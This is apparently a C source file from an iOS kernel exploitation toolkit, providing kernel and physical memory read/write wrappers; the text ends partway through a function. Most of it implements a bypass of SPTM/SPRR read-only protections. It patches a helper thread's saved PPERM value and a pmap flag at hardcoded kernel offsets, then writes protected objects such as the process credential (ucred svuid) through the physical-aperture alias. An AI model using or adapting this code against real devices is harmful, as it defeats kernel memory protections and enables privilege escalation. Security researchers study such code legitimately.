#include "primitives.h"
#include "kernel.h"
#include "info.h"
#include "translation.h"
#include "pte.h"
#include "util.h"
#include <errno.h>
#include <string.h>
#include <sys/sysctl.h>
#include <sys/resource.h>
#include <pthread.h>
#include <mach/mach.h>
#include <unistd.h>

struct kernel_primitives gPrimitives = { 0 };

// When the kernel R/W primitive is a direct virtual-address read/write (Terminus),
// SPTM RO-zone objects such as ucred/proc_ro can still be written through their
// physical-aperture alias. XNU's own pmap_ro_zone_memcpy() uses that same alias.
static bool gUsePaptWrites = false;

// Per-thread saved SPRR state in the kernel thread_t (from iOS 27.0 24A435
// context-switch disassembly): [thread+0x1a0] = UPERM, [thread+0x1d8] = PPERM.
// PPERM bits [8:11] are the selector2 (RO-zone aperture) permission nibble:
// 0xa = read-only, 0xb = read-write.
#define PAPT_SAVED_UPERM_OFF      0x1a0ULL
#define PAPT_SAVED_PPERM_OFF      0x1d8ULL
#define PAPT_PPERM_NIBBLE_MASK    0xf00ULL
#define PAPT_PPERM_NIBBLE_RW      0xb00ULL
#define PAPT_THREAD_MAP_OFF       0x418ULL
#define PAPT_VM_MAP_PMAP_OFF      0x58ULL
#define PAPT_PMAP_PPERM_FLAG_OFF  0x73ULL
#define PAPT_PMAP_SWITCH_GATE_STATIC 0xfffffff007bffa40ULL
#define PAPT_KERNEL_PMAP_STATIC   0xfffffff00ad4cb90ULL
#define PAPT_MAX_CHUNKS           64

typedef struct {
	uint64_t alias;
	uint64_t kaddr;
	const void *src;
	size_t size;
	int index;
	int result;
} PaptChunk;

typedef struct {
	PaptChunk chunks[PAPT_MAX_CHUNKS];
	int count;
	int doLog;
	int result;
} PaptRequest;

static pthread_t gPaptHelperThread;
static int gPaptHelperStarted = 0;
static uint64_t gPaptHelperKThread = 0;
static pthread_mutex_t gPaptCallMutex = PTHREAD_MUTEX_INITIALIZER;
static pthread_mutex_t gPaptStateMutex = PTHREAD_MUTEX_INITIALIZER;
static pthread_cond_t gPaptReadyCond = PTHREAD_COND_INITIALIZER;
static pthread_cond_t gPaptReqCond = PTHREAD_COND_INITIALIZER;
static pthread_cond_t gPaptDoneCond = PTHREAD_COND_INITIALIZER;
static int gPaptHelperReady = 0;
static int gPaptReqPending = 0;
static int gPaptReqDone = 0;
static PaptRequest gPaptReq;
// Diag8 handshake: the helper signals stage 1 immediately after its wake
// context switch has restored PPERM=0xb from [thread+0x1d8]. The dispatcher
// then clears the pmap +0x73 bit0 so copyio's post-copy path (which resets
// PPERM to 0x2020a52a302abae6) is skipped, before releasing the helper to
// perform the socket syscall with selector2 still writable.
static volatile int gPaptHelperStage = 0;
static uint64_t gPaptPmapFlagAddr = 0;
static uint64_t gPaptPmapFlagOff = 0;
static uint64_t gPaptPmapFlagOn = 0;

// Write to a normal kernel virtual mapping from the calling thread. Used to
// patch the helper's saved PPERM in its thread_t (ordinary writable zone
// memory), not via the selector2 aperture alias, because selector2 itself is
// read-only in the caller's PPERM until the helper switch-in installs 0xb.
static int papt_write_virtual_direct(uint64_t kaddr, const void *input, size_t size)
{
	if (!gPrimitives.kwritebuf) return -1;
	return gPrimitives.kwritebuf(kaddr, input, size);
}

// Strip the PAC from a 39-bit kernel/data pointer. The map and pmap pointers
// fetched below are signed with address-derived PAC keys (modifiers 0x9e54 and
// 0x250c in the context-switch disassembly); the canonical 39-bit value is
// what the hardware dereferences after authentication.
static uint64_t papt_canon_ptr39(uint64_t raw)
{
	const uint64_t mask = (UINT64_C(1) << 39) - 1;
	uint64_t value = raw & mask;
	return (value & (UINT64_C(1) << 38)) ? (value | ~mask) : value;
}

// thread->map at +0x418, then map->pmap at +0x58. The kernel's context-switch
// path reads pmap flags at +0x6e/+0x73: +0x6e bit0 or +0x73 bit0 enable saving
// UPERM/PPERM for the outgoing thread, and +0x73 bit0 is also required to
// restore PPERM for the incoming thread. Without +0x73 bit0, patching the
// helper's saved PPERM at [thread+0x1d8] has no effect on switch-in.
static uint64_t papt_thread_pmap(uint64_t thread, uint64_t *mapOut)
{
	if (!thread) return 0;
	uint64_t map = papt_canon_ptr39(kread64(thread + PAPT_THREAD_MAP_OFF));
	if (mapOut) *mapOut = map;
	if (!map) return 0;
	return papt_canon_ptr39(kread64(map + PAPT_VM_MAP_PMAP_OFF));
}

static void papt_log_pmap(const char *tag, uint64_t thread)
{
	if (!thread) {
		termdiag("papt_pmap[%s]: no thread", tag);
		return;
	}
	uint64_t mapRaw = kread64(thread + PAPT_THREAD_MAP_OFF);
	uint64_t map = papt_canon_ptr39(mapRaw);
	uint64_t pmapRaw = map ? kread64(map + PAPT_VM_MAP_PMAP_OFF) : 0;
	uint64_t pmap = papt_canon_ptr39(pmapRaw);
	uint64_t q68 = pmap ? kread64(pmap + 0x68) : 0;
	uint64_t q70 = pmap ? kread64(pmap + 0x70) : 0;
	termdiag("papt_pmap[%s]: thread=%#llx mapRaw=%#llx map=%#llx pmapRaw=%#llx pmap=%#llx q68=%#llx q70=%#llx b6e=%#x b6f=%#x b73=%#x b75=%#x",
		tag, thread, mapRaw, map, pmapRaw, pmap, q68, q70,
		(unsigned)((q68 >> 48) & 0xff), (unsigned)((q68 >> 56) & 0xff),
		(unsigned)((q70 >> 24) & 0xff), (unsigned)((q70 >> 40) & 0xff));
}

static int papt_refresh_pmap_flag_cache(int verbose)
{
	if (!gPaptHelperKThread) return -1;
	uint64_t map = 0;
	uint64_t pmap = papt_thread_pmap(gPaptHelperKThread, &map);
	if (!pmap) return -1;
	uint64_t q = kread64(pmap + 0x70);
	gPaptPmapFlagAddr = pmap + 0x70;
	gPaptPmapFlagOff = q & ~(UINT64_C(1) << 24); // byte +0x73, bit0 clear
	gPaptPmapFlagOn = gPaptPmapFlagOff | (UINT64_C(1) << 24);
	if (verbose) {
		termdiag("papt_pmap: cache map=%#llx pmap=%#llx q70=%#llx on=%#llx off=%#llx b73Before=%#x",
			map, pmap, q, gPaptPmapFlagOn, gPaptPmapFlagOff,
			(unsigned)((q >> 24) & 0xff));
	}
	return 0;
}

static int papt_write_pmap_pperrm_flag(int enable, int verify, int verbose)
{
	if (!gPaptPmapFlagAddr && papt_refresh_pmap_flag_cache(verbose) != 0) return -1;
	uint64_t want = enable ? gPaptPmapFlagOn : gPaptPmapFlagOff;
	int wr = papt_write_virtual_direct(gPaptPmapFlagAddr, &want, 8);
	uint64_t after = verify ? kread64(gPaptPmapFlagAddr) : want;
	if (verbose) {
		termdiag("papt_pmap: write enable=%d addr=%#llx wanted=%#llx wr=%d readback=%#llx b73=%#x",
			enable, gPaptPmapFlagAddr, want, wr, after,
			(unsigned)((after >> 24) & 0xff));
	}
	return (((after >> 24) & 1) == (enable ? 1U : 0U)) ? 0 : -1;
}

static int papt_patch_pmap_pperrm_flag(int verbose)
{
	return papt_write_pmap_pperrm_flag(1, 1, verbose);
}

// Wait until the idle helper has actually blocked in the kernel, patch its
// saved PPERM nibble, then verify it stuck across a short settle delay.
static int papt_patch_helper_pperm(int verbose)
{
	if (!gPaptHelperKThread) return -1;
	uint64_t va = gPaptHelperKThread + PAPT_SAVED_PPERM_OFF;
	for (int attempt = 0; attempt < 10; attempt++) {
		usleep(2000);
		uint64_t saved = kread64(va);
		uint64_t patched = (saved & ~PAPT_PPERM_NIBBLE_MASK) | PAPT_PPERM_NIBBLE_RW;
		int wr = 0;
		if (patched != saved) {
			wr = papt_write_virtual_direct(va, &patched, 8);
		}
		usleep(300);
		uint64_t after = kread64(va);
		if ((after & PAPT_PPERM_NIBBLE_MASK) == PAPT_PPERM_NIBBLE_RW) {
			if (verbose) {
				termdiag("papt_dispatch: patch va=%#llx saved=%#llx wanted=%#llx wr=%d readback=%#llx attempt=%d",
					va, saved, patched, wr, after, attempt);
			}
			return 0;
		}
		if (verbose) {
			termdiag("papt_dispatch: patch retry va=%#llx saved=%#llx wanted=%#llx wr=%d after=%#llx attempt=%d",
				va, saved, patched, wr, after, attempt);
		}
	}
	return -1;
}

// Runs requests on the helper thread. The helper is blocked on gPaptReqCond
// when idle; the caller patches the helper's saved PPERM before waking it so
// the scheduler restores selector2 with write permission when it switches in.
static void *papt_helper_main(void *arg)
{
	(void)arg;
	pthread_mutex_lock(&gPaptStateMutex);
	gPaptHelperReady = 1;
	pthread_cond_broadcast(&gPaptReadyCond);
	for (;;) {
		while (!gPaptReqPending) {
			pthread_cond_wait(&gPaptReqCond, &gPaptStateMutex);
		}
		gPaptReqPending = 0;
		// Copy the request now, while the pmap +0x73 flag is still set and
		// any preemption restores PPERM=0xb. No syscalls here: they would hit
		// copyio's post-copy PPERM reset while the flag is still set.
		PaptRequest reqCopy = gPaptReq;
		// The wake context switch restored PPERM=0xb from [thread+0x1d8]
		// because pmap +0x73 bit0 was set. Signal the dispatcher and spin in
		// userland (no syscalls) while it clears that bit, so copyio will
		// not reset PPERM before the socket stores reach the alias.
		__atomic_store_n(&gPaptHelperStage, 1, __ATOMIC_RELEASE);
		while (__atomic_load_n(&gPaptHelperStage, __ATOMIC_ACQUIRE) != 2) {
			__asm__ volatile("yield" ::: "memory");
		}

		// Keep gPaptStateMutex held across the store: unlocking it is an
		// extra libc path before the alias write. The dispatcher does not
		// take this mutex until after it has released stage 2.
		// No diagnostic syscalls here before the raw carrier sends: the
		// first alias write must happen before anything can reset the
		// restored PPERM nibble.
		int pr = 0;
		for (int i = 0; i < reqCopy.count; i++) {
			PaptChunk *c = &reqCopy.chunks[i];
			uint64_t dst = c->alias ? c->alias : c->kaddr;
			int r;
			if (gPrimitives.papt_raw_store) {
				r = gPrimitives.papt_raw_store(dst, c->src, c->size);
			} else {
				r = gPrimitives.kwritebuf(dst, c->src, c->size);
			}
			c->result = r;
			if (r != 0 && pr == 0) pr = r;
		}
		if (reqCopy.doLog) {
			termdiag("papt_helper: completed count=%d result=%d raw=%p",
				reqCopy.count, pr, (void *)gPrimitives.papt_raw_store);
		}

		for (int i = 0; i < reqCopy.count; i++) {
			gPaptReq.chunks[i].result = reqCopy.chunks[i].result;
		}
		gPaptReq.result = pr;
		__atomic_store_n(&gPaptReqDone, 1, __ATOMIC_RELEASE);
		pthread_cond_broadcast(&gPaptDoneCond);
		// Top of loop re-checks gPaptReqPending with the mutex still held;
		// pthread_cond_wait releases it for the dispatcher to collect results.
	}
	return NULL;
}

static void papt_helper_start(void)
{
	if (gPaptHelperStarted) return;
	pthread_mutex_lock(&gPaptCallMutex);
	if (gPaptHelperStarted) {
		pthread_mutex_unlock(&gPaptCallMutex);
		return;
	}
	pthread_mutex_lock(&gPaptStateMutex);
	int err = pthread_create(&gPaptHelperThread, NULL, papt_helper_main, NULL);
	if (err == 0) {
		while (!gPaptHelperReady) {
			pthread_cond_wait(&gPaptReadyCond, &gPaptStateMutex);
		}
	}
	pthread_mutex_unlock(&gPaptStateMutex);
	if (err != 0) {
		termdiag("papt_helper: pthread_create failed err=%d", err);
		pthread_mutex_unlock(&gPaptCallMutex);
		return;
	}
	gPaptHelperStarted = 1;

	mach_port_t helperPort = pthread_mach_thread_np(gPaptHelperThread);
	mach_port_t mainPort = pthread_mach_thread_np(pthread_self());
	uint64_t task = task_self();
	uint64_t kthread = task_get_ipc_port_kobject(task, helperPort);
	uint64_t kmain = task_get_ipc_port_kobject(task, mainPort);
	gPaptHelperKThread = kthread;
	termdiag("papt_helper: task=%#llx helperPort=%u helperThread=%#llx mainPort=%u mainThread=%#llx",
		task, (unsigned)helperPort, kthread, (unsigned)mainPort, kmain);
	if (kthread) {
		for (uint64_t off = 0x180; off <= 0x200; off += 8) {
			termdiag("papt_helper: sprr[%#llx] helper=%#llx main=%#llx",
				off, kread64(kthread + off), kmain ? kread64(kmain + off) : 0);
		}
		termdiag_dump_translation("papt_helper_thread", kthread);
		papt_log_pmap("helper_before", kthread);
		papt_log_pmap("main_before", kmain);
		uint64_t slide = kconstant(slide);
		uint64_t kpmap = slide + PAPT_KERNEL_PMAP_STATIC;
		uint64_t kq68 = kread64(kpmap + 0x68);
		uint64_t kq70 = kread64(kpmap + 0x70);
		uint32_t gate = kread32(slide + PAPT_PMAP_SWITCH_GATE_STATIC);
		termdiag("papt_pmap: slide=%#llx kernel_pmap=%#llx kq68=%#llx kq70=%#llx kb6e=%#x kb73=%#x kb75=%#x switchGate=%#x",
			slide, kpmap, kq68, kq70,
			(unsigned)((kq68 >> 48) & 0xff), (unsigned)((kq70 >> 24) & 0xff),
			(unsigned)((kq70 >> 40) & 0xff), gate);
		int pf = papt_patch_pmap_pperrm_flag(1);
		termdiag("papt_helper: pmap flag patch result=%d", pf);
		papt_log_pmap("helper_after", kthread);
		papt_log_pmap("main_after", kmain);
		int pr = papt_patch_helper_pperm(1);
		termdiag("papt_helper: init pperm patch result=%d savedNow=%#llx",
			pr, kread64(kthread + PAPT_SAVED_PPERM_OFF));
	} else {
		termdiag("papt_helper: helper kernel thread lookup failed");
	}
	pthread_mutex_unlock(&gPaptCallMutex);
}

static int papt_dispatch_chunks(PaptRequest *req)
{
	if (!gPaptHelperStarted) {
		// Fallback: direct physical-aperture write from this thread.
		int pr = 0;
		for (int i = 0; i < req->count; i++) {
			PaptChunk *c = &req->chunks[i];
			uint64_t dst = c->alias ? c->alias : c->kaddr;
			int r = gPrimitives.kwritebuf(dst, c->src, c->size);
			req->chunks[i].result = r;
			if (r != 0 && pr == 0) pr = r;
		}
		return pr;
	}
	pthread_mutex_lock(&gPaptCallMutex);
	if (gPaptHelperKThread) {
		static int patchLogs = 0;
		int pf = papt_patch_pmap_pperrm_flag(patchLogs < 12);
		if (pf != 0) {
			termdiag("papt_dispatch: pmap flag patch failed pf=%d", pf);
		}
		int pr = papt_patch_helper_pperm(patchLogs < 12);
		if (patchLogs < 12) patchLogs++;
		if (pr != 0) {
			termdiag("papt_dispatch: pperm patch failed pr=%d", pr);
		}
	}
	pthread_mutex_lock(&gPaptStateMutex);
	gPaptReq = *req;
	gPaptReqDone = 0;
	__atomic_store_n(&gPaptHelperStage, 0, __ATOMIC_RELEASE);
	gPaptReqPending = 1;
	pthread_cond_broadcast(&gPaptReqCond);
	pthread_mutex_unlock(&gPaptStateMutex);

	// Wait for the helper's wake context switch to restore PPERM=0xb from
	// [thread+0x1d8] (pmap +0x73 bit0 is still set during this wait). Busy-wait
	// without syscalls so this thread keeps its CPU and the woken helper is
	// scheduled on a different core. While the flag stays 1, any preemption of
	// the helper harmlessly saves/restores PPERM=0xb.
	int stage1 = 0;
	int cf = -1;
	if (gPaptPmapFlagAddr) {
		for (int i = 0; i < 500000000; i++) {
			if (__atomic_load_n(&gPaptHelperStage, __ATOMIC_ACQUIRE) == 1) {
				stage1 = 1;
				break;
			}
			__asm__ volatile("yield" ::: "memory");
		}
		if (!stage1) {
			termdiag("papt_dispatch: stage1 timeout stage=%d", gPaptHelperStage);
		}
		// Clear the pmap +0x73 bit0 using the no-logging raw carrier store.
		// krw_kwritebuf's termdiag calls take milliseconds per line, which left
		// the helper spinning long enough to be preempted after the flag cleared.
		for (int i = 0; i < 4; i++) {
			uint64_t off = gPaptPmapFlagOff;
			if (gPrimitives.papt_raw_store) {
				cf = gPrimitives.papt_raw_store(gPaptPmapFlagAddr, &off, 8);
			} else {
				cf = papt_write_virtual_direct(gPaptPmapFlagAddr, &off, 8);
			}
			if (cf == 0) break;
			usleep(50);
		}
		if (cf != 0) {
			termdiag("papt_dispatch: pmap flag clear failed cf=%d", cf);
		}
	}
	// Release the helper immediately. From here the flag=0 window must be
	// short and syscall-free on this thread until the helper's first alias
	// write lands; do not usleep or log before the helper finishes.
	__atomic_store_n(&gPaptHelperStage, 2, __ATOMIC_RELEASE);
	while (!__atomic_load_n(&gPaptReqDone, __ATOMIC_ACQUIRE)) {
		__asm__ volatile("yield" ::: "memory");
	}

	pthread_mutex_lock(&gPaptStateMutex);
	while (!gPaptReqDone) {
		pthread_cond_wait(&gPaptDoneCond, &gPaptStateMutex);
	}
	int r = gPaptReq.result;
	static int handshakeLogs = 0;
	if (handshakeLogs < 16) {
		uint64_t flagAfter = gPaptPmapFlagAddr ? kread64(gPaptPmapFlagAddr) : 0;
		termdiag("papt_dispatch: handshake stage1=%d clear=%d flagAfter=%#llx b73=%#x",
			stage1, cf, flagAfter, (unsigned)((flagAfter >> 24) & 0xff));
		handshakeLogs++;
	}
	if (req->doLog) {
		for (int i = 0; i < req->count; i++) {
			termdiag("papt_write #%d returned pr=%d",
				gPaptReq.chunks[i].index, gPaptReq.chunks[i].result);
		}
	}
	pthread_mutex_unlock(&gPaptStateMutex);
	pthread_mutex_unlock(&gPaptCallMutex);
	return r;
}

void primitives_set_papt_writes(bool enabled)
{
	gUsePaptWrites = enabled;
	termdiag("primitives_set_papt_writes enabled=%d kread=%p kwrite=%p raw=%p physwrite=%p phystokv=%p vtophys=%p",
		enabled, (void *)gPrimitives.kreadbuf, (void *)gPrimitives.kwritebuf,
		(void *)gPrimitives.papt_raw_store,
		(void *)gPrimitives.physwritebuf, (void *)gPrimitives.phystokv, (void *)gPrimitives.vtophys);
}

bool primitives_uses_papt_writes(void)
{
	return gUsePaptWrites;
}

static int _kwritebuf_papt(uint64_t kaddr, const void *input, size_t size)
{
	static int logCount = 0;
	int pr = 0;
	bool anyLog = false;
	termdiag("papt_write: begin kaddr=%#llx size=%zu kwrite=%p vtophys=%p phystokv=%p",
		kaddr, size, (void *)gPrimitives.kwritebuf,
		(void *)gPrimitives.vtophys, (void *)gPrimitives.phystokv);
	if (!gPaptHelperStarted) {
		// Serialize lazy helper startup with dispatch.
		papt_helper_start();
	}

	PaptRequest req;
	memset(&req, 0, sizeof(req));
	uint64_t cur = kaddr;
	size_t left = size;
	while (left > 0) {
		if (req.count == PAPT_MAX_CHUNKS) {
			int r = papt_dispatch_chunks(&req);
			if (r != 0 && pr == 0) pr = r;
			req.count = 0;
			memset(req.chunks, 0, sizeof(req.chunks));
		}
		uint64_t pageOff = cur & (vm_real_kernel_page_size - 1);
		size_t chunk = left;
		size_t pageLeft = (size_t)(vm_real_kernel_page_size - pageOff);
		if (chunk > pageLeft) chunk = pageLeft;

		bool logThis = (logCount < 200);
		int index = logCount + 1;
		if (logThis) logCount++;
		errno = 0;
		uint64_t pa = kvtophys(cur);
		int walkErrno = errno;
		uint64_t alias = pa ? phystokv(pa) : 0;
		if (logThis) {
			anyLog = true;
			termdiag("papt_write #%d va=%#llx size=%zu pa=%#llx walkErrno=%d alias=%#llx direct_kwrite=%p",
				index, cur, chunk, pa, walkErrno, alias, (void *)gPrimitives.kwritebuf);
			termdiag_dump_translation("papt_write_target", cur);
			if (alias) {
				termdiag_dump_translation("papt_write_alias", alias);
			}
		}
		PaptChunk *c = &req.chunks[req.count++];
		c->alias = alias;
		c->kaddr = cur;
		c->src = (const uint8_t *)input + (cur - kaddr);
		c->size = chunk;
		c->index = index;
		c->result = 0;
		cur += chunk;
		left -= chunk;
	}
	if (req.count) {
		req.doLog = anyLog;
		int r = papt_dispatch_chunks(&req);
		if (r != 0 && pr == 0) pr = r;
	}
	termdiag("papt_write: done kaddr=%#llx size=%zu pr=%d", kaddr, size, pr);
	return pr;
}

void primitives_pperm_selftest(void)
{
	termdiag("pperm_selftest: ENTER helperStarted=%d helperThread=%#llx gUsePaptWrites=%d kwritebuf=%p vtophys=%p phystokv=%p cpuTTEP=%#llx",
		gPaptHelperStarted, gPaptHelperKThread, gUsePaptWrites,
		(void *)gPrimitives.kwritebuf, (void *)gPrimitives.vtophys,
		(void *)gPrimitives.phystokv, kconstant(cpuTTEP));
	if (!gPaptHelperStarted) {
		papt_helper_start();
		termdiag("pperm_selftest: after start helperStarted=%d helperThread=%#llx",
			gPaptHelperStarted, gPaptHelperKThread);
	}
	struct rlimit rl = {0};
	getrlimit(RLIMIT_NOFILE, &rl);
	termdiag("pperm_selftest: rlimit_nofile cur=%llu max=%llu",
		(unsigned long long)rl.rlim_cur, (unsigned long long)rl.rlim_max);

	uint64_t proc = proc_self();
	uint64_t task = proc_task(proc);
	uint64_t ucred = proc_ucred(proc);
	if (!proc || !task || !ucred) {
		termdiag("pperm_selftest: missing proc=%#llx task=%#llx ucred=%#llx", proc, task, ucred);
		return;
	}
	uint64_t target = ucred + koffsetof(ucred, svuid);
	uint32_t orig = kread32(target);
	errno = 0;
	uint64_t pa = kvtophys(target);
	int walkErrno = errno;
	uint64_t alias = pa ? phystokv(pa) : 0;
	uint32_t aliasVal = alias ? kread32(alias) : 0;
	termdiag("pperm_selftest: proc=%#llx task=%#llx ucred=%#llx target=%#llx orig=%#x pa=%#llx walkErrno=%d alias=%#llx aliasVal=%#x",
		proc, task, ucred, target, orig, pa, walkErrno, alias, aliasVal);
	termdiag_dump_translation("pperm_selftest_target", target);
	if (alias) termdiag_dump_translation("pperm_selftest_alias", alias);

	uint64_t helperSaved = gPaptHelperKThread ? kread64(gPaptHelperKThread + PAPT_SAVED_PPERM_OFF) : 0;
	termdiag("pperm_selftest: before write helperSavedPPERM=%#llx", helperSaved);
	int r = kwrite32(target, orig);
	uint32_t after = kread32(target);
	uint64_t helperAfter = gPaptHelperKThread ? kread64(gPaptHelperKThread + PAPT_SAVED_PPERM_OFF) : 0;
	termdiag("pperm_selftest: kwrite32 same-value returned %d readback=%#x helperSavedAfter=%#llx papt=%d",
		r, after, helperAfter, primitives_uses_papt_writes());
}

// Wrappers physical <-> virtual

void enumerate_pages(uint64_t start, size_t size, uint64_t pageSize, bool (^block)(uint64_t curStart, size_t curSize))
{
	uint64_t curStart = start;
	size_t sizeLeft = size;
	bool c = true;
	while (sizeLeft > 0 && c) {
		uint64_t pageOffset = curStart & (pageSize - 1);
		uint64_t readSize = min(sizeLeft, pageSize - pageOffset);
		c = block(curStart, readSize);
		curStart += readSize;
		sizeLeft -= readSize;
	}
}

int _kreadbuf_phys(uint64_t kaddr, void* output, size_t size)
{
	memset(output, 0, size);

	__block int pr = 0;
	enumerate_pages(kaddr, size, vm_real_kernel_page_size, ^bool(uint64_t curKaddr, size_t curSize){
		uint64_t curPhys = kvtophys(curKaddr);
		if (curPhys == 0 && errno != 0) {
			pr = errno;
			return false;
		}
		pr = physreadbuf(curPhys, &output[curKaddr - kaddr], curSize);
		if (pr != 0) {
			return false;
		}
		return true;
	});
	return pr;
}

int _kwritebuf_phys(uint64_t kaddr, const void* input, size_t size)
{
	__block int pr = 0;
	enumerate_pages(kaddr, size, vm_real_kernel_page_size, ^bool(uint64_t curKaddr, size_t curSize){
		uint64_t curPhys = kvtophys(curKaddr);
		if (curPhys == 0 && errno != 0) {
			pr = errno;
			return false;
		}
		pr = physwritebuf(curPhys, &input[curKaddr - kaddr], curSize);
		if (pr != 0) {
			return false;
		}
		return true;
	});
	return pr;
}

int _physreadbuf_virt(uint64_t physaddr, void* output, size_t size)
{
	memset(output, 0, size);

	__block int pr = 0;
	enumerate_pages(physaddr, size, vm_real_kernel_page_size, ^bool(uint64_t curPhys, size_t curSize){
		uint64_t curKaddr = phystokv(curPhys);
		if (curKaddr == 0 && errno != 0) {
			pr = errno;
			return false;
		}
		pr = kreadbuf(curKaddr, &output[curPhys - physaddr], curSize);
		if (pr != 0) {
			return false;
		}
		return true;
	});
	return pr;
}

int _physwritebuf_virt(uint64_t physaddr, const void* input, size_t size)
{
	static int logCount = 0;
	__block int pr = 0;
	enumerate_pages(physaddr, size, vm_real_kernel_page_size, ^bool(uint64_t curPhys, size_t curSize){
		uint64_t curKaddr = phystokv(curPhys);
		if (logCount++ < 50) {
			termdiag("physwrite_virt pa=%#llx size=%zu -> va=%#llx kwritebuf=%p", curPhys, curSize, curKaddr, (void *)gPrimitives.kwritebuf);
		}
		if (curKaddr == 0 && errno != 0) {
			pr = errno;
			return false;
		}
		pr = kwritebuf(curKaddr, &input[curPhys - physaddr], curSize);
		if (pr != 0) {
			return false;
		}
		return true;
	});
	return pr;
}

// Wrappers to gPrimitives

int kreadbuf(uint64_t kaddr, void* output, size_t size)
{
	if (gPrimitives.kreadbuf) {
		return gPrimitives.kreadbuf(kaddr, output, size);
	}
	else if (gPrimitives.physreadbuf && gPrimitives.vtophys) {
		return _kreadbuf_phys(kaddr, output, size);
	}
	return -1;
}

int kwritebuf(uint64_t kaddr, const void* input, size_t size)
{
	if (gPrimitives.kwritebuf) {
		if (gUsePaptWrites && gPrimitives.vtophys && gPrimitives.phystokv) {
			return _kwritebuf_papt(kaddr, input, size);
		}
		return gPrimitives.kwritebuf(kaddr, input, size);
	}
	else if (gPrimitives.physwritebuf && gPrimitives.vtophys) {
		return _kwritebuf_phys(kaddr, input, size);
	}
	return -1;
}

int physreadbuf(uint64_t physaddr, void* output, size_t size)
{
	if (gPrimitives.physreadbuf) {
		return gPrimitives.physreadbuf(physaddr, output, size);
	}
	else if (gPrimitives.kreadbuf && gPrimitives.phystokv) {
		return _physreadbuf_virt(physaddr, output, size);
	}
	return -1;
}

int physwritebuf(uint64_t physaddr, const void* input, size_t size)
{
	if (gPrimitives.physwritebuf) {
		return gPrimitives.physwritebuf(physaddr, input, size);
	}
	else if (gPrimitives.kwritebuf && gPrimitives.phystokv) {
		return _physwritebuf_virt(physaddr, input, size);
	}
	return -1;
}

int vreadbuf(uint64_t tte_p, const void *addr, void *outdata, size_t datalen)
{
	__block bool success = true;
	enumerate_pages((uint64_t)addr, datalen, vm_real_kernel_page_size, ^bool(uint64_t curStart, size_t curSize){
		uint64_t curPA = vtophys(tte_p, curStart);
		if (curPA == 0) {
			success = false;
			return success;
		}
		success = physreadbuf(curPA, &outdata[curStart - (uint64_t)addr], curSize) == 0;
		return success;
	});
	return success ? 0 : -1;
}

int vwritebuf(uint64_t tte_p, const void *addr, const void *indata, size_t datalen)
{
	__block bool success = true;
	enumerate_pages((uint64_t)addr, datalen, vm_real_kernel_page_size, ^bool(uint64_t curStart, size_t curSize){
		uint64_t curPA = vtophys(tte_p, curStart);
		if (curPA == 0) {
			success = false;
			return success;
		}
		success = physwritebuf(curPA, &indata[curStart - (uint64_t)addr], curSize) == 0;
		return success;
	});
	return success ? 0 : -1;
}

int proc_vreadbuf(uint64_t proc, const void *addr, void *outdata, size_t datalen)
{
	uint64_t task = proc_task(proc);
	if (!task) return -1;
	uint64_t map = kread_ptr(task + koffsetof(task, map));
	if (!map) return -1;
	uint64_t pmap = kread_ptr(map + koffsetof(vm_map, pmap));
	if (!pmap) return -1;
	uint64_t ttep = kread64(pmap + koffsetof(pmap, ttep));
	if (!ttep) return -1;
	return vreadbuf(ttep, addr, outdata, datalen);
}

int proc_vwritebuf(uint64_t proc, const void *addr, const void *indata, size_t datalen)
{
	uint64_t task = proc_task(proc);
	if (!task) return -1;
	uint64_t map = kread_ptr(task + koffsetof(task, map));
	if (!map) return -1;
	uint64_t pmap = kread_ptr(map + koffsetof(vm_map, pmap));
	if (!pmap) return -1;
	uint64_t ttep = kread64(pmap + koffsetof(pmap, ttep));
	if (!ttep) return -1;
	return vwritebuf(ttep, addr, indata, datalen);
}

// Convenience Wrappers

uint64_t physread64(uint64_t pa)
{
	uint64_t v;
	physreadbuf(pa, &v, sizeof(v));
	return v;
}

uint64_t physread_ptr(uint64_t pa)
{
	return UNSIGN_PTR(physread64(pa));
}

uint32_t physread32(uint64_t pa)
{
	uint32_t v;
	physreadbuf(pa, &v, sizeof(v));
	return v;
}

uint16_t physread16(uint64_t pa)
{
	uint16_t v;
	physreadbuf(pa, &v, sizeof(v));
	return v;
}

uint8_t physread8(uint64_t pa)
{
	uint8_t v;
	physreadbuf(pa, &v, sizeof(v));
	return v;
}


int physwrite64(uint64_t pa, uint64_t v)
{
	return physwritebuf(pa, &v, sizeof(v));
}

int physwrite32(uint64_t pa, uint32_t v)
{
	return physwritebuf(pa, &v, sizeof(v));
}

int physwrite16(uint64_t pa, uint16_t v)
{
	return physwritebuf(pa, &v, sizeof(v));
}

int physwrite8(uint64_t pa, uint8_t v)
{
	return physwritebuf(pa, &v, sizeof(v));
}


uint64_t kread64(uint64_t va)
{
	uint64_t v;
	kreadbuf(va, &v, sizeof(v));
	return v;
}

uint64_t kread_ptr(uint64_t va)
{
	return UNSIGN_PTR(kread64(va));
}

uint64_t kread_smrptr(uint64_t va)
{
	uint64_t value = kread_ptr(va);

	uint64_t bits = (kconstant(smrBase) << (62-kconstant(T1SZ_BOOT)));

	uint64_t case1 = 0xFFFFFFFFFFFFC000 & ~bits;
	uint64_t case2 = 0xFFFFFFFFFFFFFFE0 & ~bits;

	if ((value & bits) == 0) {
		if (value) {
			value = (value & case1) | bits;
		}
	}
	else {
		value = (value & case2) | bits;
	}

	return value;
}

uint32_t kread32(uint64_t va)
{
	uint32_t v;
	kreadbuf(va, &v, sizeof(v));
	return v;
}

uint16_t kread16(uint64_t va)
{
	uint16_t v;
	kreadbuf(va, &v, sizeof(v));
	return v;
}

uint8_t kread8(uint64_t va)
{
	uint8_t v;
	kreadbuf(va, &v, sizeof(v));
	return v;
}


int kwrite64(uint64_t va, uint64_t v)
{
	return kwritebuf(va, &v, sizeof(v));
}

int kwrite_ptr(uint64_t kaddr, uint64_t pointer, uint16_t salt)
{
	if (host_is_arm64e()) {
		if (!gPrimitives.kexec || !kgadget(pacda)) return -1;
		kwrite64(kaddr, kptr_sign(kaddr, pointer, salt));
	}
	else {
		kwrite64(kaddr, pointer);
	}
	return 0;
}

int kwrite32(uint64_t va, uint32_t v)
{
	return kwritebuf(va, &v, sizeof(v));
}

int kwrite16(uint64_t va, uint16_t v)
{
	return kwritebuf(va, &v, sizeof(v));
}

int kwrite8(uint64_t va, uint8_t v)
{
	return kwritebuf(va, &v, sizeof(v));
}

int physaccess_mapped(uint64_t pa, uint64_t size, kernel_map_accessor accessorBlock)
{
	if (gPrimitives.physaccess_mapped) {
		return gPrimitives.physaccess_mapped(pa, size, accessorBlock);
	}
	return -1;
}

int kaccess_mapped(uint64_t va, uint64_t size, kernel_map_accessor accessorBlock)
